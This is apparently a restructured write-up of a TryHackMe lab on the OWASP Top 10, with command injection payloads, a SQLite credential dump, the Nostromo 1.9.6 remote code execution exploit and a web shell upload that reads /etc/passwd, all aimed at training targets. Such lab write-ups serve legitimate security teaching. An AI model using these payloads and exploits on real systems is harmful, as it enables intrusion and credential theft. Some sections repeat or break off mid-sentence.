# OWASP Top 10 2021

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-04F66556B43C738D`
> Repository: jesusgavancho/TryHackMe_and_HackTheBox
> Original path: OWASP Top 10 - 2021.md
> Source: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/OWASP%20Top%2010%20-%202021.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `hash_cracking`
**Platform:** OWASP Top 10 2021.md
**Difficulty:** 

## Description

Learn about and exploit each of the OWASP Top 10 vulnerabilities; the 10 most critical web security risks.

## Concept

Learn about and exploit each of the OWASP Top 10 vulnerabilities; the 10 most critical web security risks.

## Objective

Reproduce the documented solution for OWASP Top 10 2021 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Broken Access Control (IDOR Challenge)
- Cryptographic Failures (Supporting Material 1)
- Cryptographic Failures (Supporting Material 1) (command 2)
- Cryptographic Failures (Supporting Material 1) (command 3)

## Tools

netcat, python, file, john, openssl, docker, dig

## Phases

### analysis: Broken Access Control (IDOR Challenge)

Insecure Direct Object Reference IDOR or Insecure Direct Object Reference refers to an access control vulnerability where you can access resources you wouldn't ordinarily be able to see. This occurs when the programmer exposes a Direct Object Reference, which is just an identifier that refers to specific objects within the server. By object, we could mean a file, a user, a bank account in a banking application, or anything really. For example, let's say we're logging into our bank account, and a

Documented artifact:
GET /note.php?note_id=0 HTTP/1.1

<REDACTED_FLAG>

### analysis: Cryptographic Failures (Supporting Material 1)

The most common way to store a large amount of data in a format easily accessible from many locations is in a database. This is perfect for something like a web application, as many users may interact with the website at any time. Database engines usually follow the Structured Query Language (SQL) syntax. In a production environment, it is common to see databases set up on dedicated servers running a database service such as MySQL or MariaDB; however, databases can also be stored as files. These

Documented artifact:
user@linux$ ls -l 
-rw-r--r-- 1 user user 8192 Feb  2 20:33 example.db
                                                                                                                                                              
user@linux$ file example.db 
example.db: SQLite 3.x database, last written using SQLite version 3039002, file counter 1, database pages 2, cookie 0x1, schema 4, UTF-8, version-valid-for 1

### analysis: Cryptographic Failures (Supporting Material 1) (command 2)

The most common way to store a large amount of data in a format easily accessible from many locations is in a database. This is perfect for something like a web application, as many users may interact with the website at any time. Database engines usually follow the Structured Query Language (SQL) syntax. In a production environment, it is common to see databases set up on dedicated servers running a database service such as MySQL or MariaDB; however, databases can also be stored as files. These

Documented artifact:
user@linux$ sqlite3 example.db                     
SQLite version 3.39.2 2022-07-21 15:24:47
Enter ".help" for usage hints.
sqlite>

### analysis: Cryptographic Failures (Supporting Material 1) (command 3)

The most common way to store a large amount of data in a format easily accessible from many locations is in a database. This is perfect for something like a web application, as many users may interact with the website at any time. Database engines usually follow the Structured Query Language (SQL) syntax. In a production environment, it is common to see databases set up on dedicated servers running a database service such as MySQL or MariaDB; however, databases can also be stored as files. These

Documented artifact:
user@linux$ sqlite3 example.db                     
SQLite version 3.39.2 2022-07-21 15:24:47
Enter ".help" for usage hints.
sqlite> .tables
customers

### analysis: Cryptographic Failures (Challenge)

It's now time to put what you've learnt into practice! For this challenge, connect to the web application at http://{target_ip}:81/. Answer the questions below Have a look around the web app. The developer has left themselves a note indicating that there is sensitive data in a specific directory. What is the name of the mentioned directory? Have a look at the source code on the /login page. /assets* Navigate to the directory you found in question one. What file stands out as being likely to co

Documented artifact:
view-source:http://{target_ip}:81/login.php

Index of /assets

    Parent Directory
    css/
    fonts/
    images/
    js/
    webapp.db

┌──(witty㉿kali)-[~/Downloads]
└─$ file webapp.db                                                   
webapp.db: SQLite 3.x database, last written using SQLite version 3022000, file counter 255, database pages 7, 1st free page 5, free pages 1, cookie 0x6, schema 4, UTF-8, version-valid-for 255

┌──(witty㉿kali)-[~/Downloads]
└─$ sqlite3 webapp.db                                                
SQLite version 3.40.1 2022-12-28 14:03:47
Enter ".help" for usage hints.
sqlite> .tables
sessions  users   
sqlite> PRAGMA table_info(sessions);
0|sessionID|TEXT|1||1
1|userID|TEXT|1||0
2|expiry|INT|1||0
sqlite> PRAGMA table_info(users);
0|userID|TEXT|1||1
1|username|TEXT|1||0
2|password|TEXT|1||0
3|admin|INT|1||0
sqlite> select * from sessions;
sqlite> select * from users;
4413096d9c933359b898b6202288a650|admin|6eea9b7ef19179a06954edd0f6c05c

### exploitation: 3.1. Command Injection

Command Injection Command Injection occurs when server-side code (like PHP) in a web application makes a call to a function that interacts with the server's console directly. An injection web vulnerability allows an attacker to take advantage of that call to execute operating system commands arbitrarily on the server. The possibilities for the attacker from here are endless: they could list files, read their contents, run some basic commands to do some recon on the server or whatever they wanted

### exploitation: 3.1. Command Injection (command 2)

Command Injection Command Injection occurs when server-side code (like PHP) in a web application makes a call to a function that interacts with the server's console directly. An injection web vulnerability allows an attacker to take advantage of that call to execute operating system commands arbitrarily on the server. The possibilities for the attacker from here are endless: they could list files, read their contents, run some basic commands to do some recon on the server or whatever they wanted

Documented artifact:
$(ls)

 ------------------------------- 
        \   ^__^
         \  (oo)\_______
            (__)\       )\/\
                ||----w |
                ||     ||

$(getent passwd | awk -F: '$3>=1000 && $1!="nobody" {print $1}')

 _ 

 - 
       \   ,__,
        \  (oo)____
           (__)    )\
              ||--|| *

$(whoami)

 ________ 

 -------- 
   \
    \
        .--.
       |o_o |
       |:_/ |
      //   \ \
     (|     | )
    /'\_   _/`\
    \___)=(___/

$(grep "^apache:" /etc/passwd | cut -d: -f7)

 _______________ 

 --------------- 
      \                    / \  //\
       \    |\___/|      /   \//  \\
            /0  0  \__  /    //  | \ \    
           /     /  \/_/    //   |  \  \  
           @_^_@'/   \/_   //    |   \   \ 
           //_^_/     \/_ //     |    \    \
        ( //) |        \///      |     \     \
      ( / /) _|_ /   )  //       |      \     _\
    ( // /) '/,_ _ _/  ( ; -.    |    _ _\.-~        .-~~~^-.
  (( / / )) ,-{

### analysis: 4. Insecure Design

Insecure Design Insecure design refers to vulnerabilities which are inherent to the application's architecture. They are not vulnerabilities regarding bad implementations or configurations, but the idea behind the whole application (or a part of it) is flawed from the start. Most of the time, these vulnerabilities occur when an improper threat modelling is made during the planning phases of the application and propagate all the way up to your final app. Some other times, insecure design vulnerab

Documented artifact:
What's your favourite color?
green
Password Reset

Success: The password for user joseph has been reset to 0LCfXYB9bpaWPE

notes.txt

Remember to move private files out of the server!

flag.txt

<REDACTED_FLAG>

cat img

### analysis: 5. Security Misconfiguration

Security Misconfiguration Security Misconfigurations are distinct from the other Top 10 vulnerabilities because they occur when security could have been appropriately configured but was not. Even if you download the latest up-to-date software, poor configurations could make your installation vulnerable. Security misconfigurations include: Poorly configured permissions on cloud services, like S3 buckets. Having unnecessary features enabled, like services, pages, accounts or privileges. Default ac

```python
import os; print(os.popen("ls -l").read())
```

**Expected:** [console ready]
>>> print('hi')
hi
>>> import os; print(os.popen("ls -l").read())
total 24
-rw-r--r--    1 root     root           249 Sep 15 05:07 Dockerfile
-rw-r--r--    1 root     root          1411 Feb  3 04:28 app.py
-rw-r--r--    1 root     root           137 Sep 15 05:05 requirements.txt
drwxr-xr-x    2 root     root          4096 Sep 15 05:06 templates
-rw-r--r--    1 root     root          8192 Mar  9 18:47 todo.db

>>> import os; print(os.popen("cat app.py").read())
import os
from flask import Flask, render_template, request, redirect, url_for
from flask_sqlalchemy import SQLAlchemy

secret_flag = "<REDACTED_FLAG>"

PROJECT_ROOT = os.path.dirname(os.path.realpath(__file__))
DATABASE = os.path.join(PROJECT_ROOT, 'todo.db')

app = Flask(__name__)
app.config['SQLALCHEMY_DATABASE_URI'] = "sqlite:////" + DATABASE
db = SQLAlchemy(app)

class Todo(db.Model):
    id = db.Column(db.Integer, primary_key=True)
    title = db.Column(db.String(80))
    complete = db.Co

### exploitation: Vulnerable and Outdated Components - Exploit

Recall that since this is about known vulnerabilities, most of the work has already been done for us. Our main job is to find out the information of the software and research it until we can find an exploit. Let's go through that with an example web application. _Nostromo 1.9.6_ What do you know? This server has the default page for the Nostromo web server. Now that we have a version number and a software name, we can use Exploit-DB to try and find an exploit for this particular version. Lucky u

Documented artifact:
user@linux$ python 47837.py
Traceback (most recent call last):
  File "47837.py", line 10, in 
    cve2019_16278.py
NameError: name 'cve2019_16278' is not defined

**Expected:** user@linux$ python2 47837.py 127.0.0.1 80 id

                                        _____-2019-16278
        _____  _______    ______   _____\    \
   _____\    \_\      |  |      | /    / |    |
  /     /|     ||     /  /     /|/    /  /___/|
 /     / /____/||\    \  \    |/|    |__ |___|/
|     | |____|/ \ \    \ |    | |       \
|     |  _____   \|     \|    | |     __/ __
|\     \|\    \   |\         /| |\    \  /  \
| \_____\|    |   | \_______/ | | \____\/    |
| |     /____/|    \ |     | /  | |    |____/|
 \|_____|    ||     \|_____|/    \|____|   | |
        |____|/                        |___|/

HTTP/1.1 200 OK
Date: Fri, 03 Feb 2023 04:58:34 GMT
Server: nostromo 1.9.6
Connection: close

uid=1001(_nostromo) gid=1001(_nostromo) groups=1001(_nostromo)

### exploitation: Vulnerable and Outdated Components - Exploit (command 2)

Recall that since this is about known vulnerabilities, most of the work has already been done for us. Our main job is to find out the information of the software and research it until we can find an exploit. Let's go through that with an example web application. _Nostromo 1.9.6_ What do you know? This server has the default page for the Nostromo web server. Now that we have a version number and a software name, we can use Exploit-DB to try and find an exploit for this particular version. Lucky u

```python
# Exploit Title: nostromo 1.9.6 - Remote Code Execution
# Date: 2019-12-31
# Exploit Author: Kr0ff
# Vendor Homepage:
# Software Link: http://www.nazgul.ch/dev/nostromo-1.9.6.tar.gz
# Version: 1.9.6
# Tested on: Debian
# CVE : CVE-2019-16278

cve2019_16278.py  # This line needs to be commented.

#!/usr/bin/env python
```

**Expected:** user@linux$ python2 47837.py 127.0.0.1 80 id

                                        _____-2019-16278
        _____  _______    ______   _____\    \
   _____\    \_\      |  |      | /    / |    |
  /     /|     ||     /  /     /|/    /  /___/|
 /     / /____/||\    \  \    |/|    |__ |___|/
|     | |____|/ \ \    \ |    | |       \
|     |  _____   \|     \|    | |     __/ __
|\     \|\    \   |\         /| |\    \  /  \
| \_____\|    |   | \_______/ | | \____\/    |
| |     /____/|    \ |     | /  | |    |____/|
 \|_____|    ||     \|_____|/    \|____|   | |
        |____|/                        |___|/

HTTP/1.1 200 OK
Date: Fri, 03 Feb 2023 04:58:34 GMT
Server: nostromo 1.9.6
Connection: close

uid=1001(_nostromo) gid=1001(_nostromo) groups=1001(_nostromo)

### analysis: Vulnerable and Outdated Components - Lab

Navigate to http://{target_ip}:84 where you'll find a vulnerable application. All the information you need to exploit it can be found online. Answer the questions below What is the content of the /opt/flag.txt file? <REDACTED_FLAG>*

**Expected:** You know it's a bookstore application. You should check for recent unauthenticated bookstore apps RCEs.

https://www.exploit-db.com/exploits/47887

┌──(witty㉿kali)-[~/Downloads]
└─$ python3 47887.py http://{target_ip}:84 
> Attempting to upload PHP web shell...
> Verifying shell upload...
> Web shell uploaded to http://{target_ip}:84/bootstrap/img/XHkm9Gmx4J.php
> Example command usage: http://{target_ip}:84/bootstrap/img/XHkm9Gmx4J.php?cmd=whoami
> Do you wish to launch a shell here? (y/n): y
RCE $ cat /opt/flag.txt
<REDACTED_FLAG>

RCE $ cat /etc/passwd
root:x:0:0:root:/root:/bin/ash
bin:x:1:1:bin:/bin:/sbin/nologin
daemon:x:2:2:daemon:/sbin:/sbin/nologin
adm:x:3:4:adm:/var/adm:/sbin/nologin
lp:x:4:7:lp:/var/spool/lpd:/sbin/nologin
sync:x:5:0:sync:/sbin:/bin/sync
shutdown:x:6:0:shutdown:/sbin:/sbin/shutdown
halt:x:7:0:halt:/sbin:/sbin/halt
mail:x:8:12:mail:/var/mail:/sbin/nologin
news:x:9:13:news:/usr/lib/news:/sbin/nologin
uucp:x:10:14:uucp:/var/spool/uucppublic:/sbin/

## Source

- Repository: `jesusgavancho/TryHackMe_and_HackTheBox`
- Path: `OWASP Top 10 - 2021.md`
- Commit: `79a1966038832fba66dd39cfa0d8a08622530192`
- URL: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/OWASP%20Top%2010%20-%202021.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
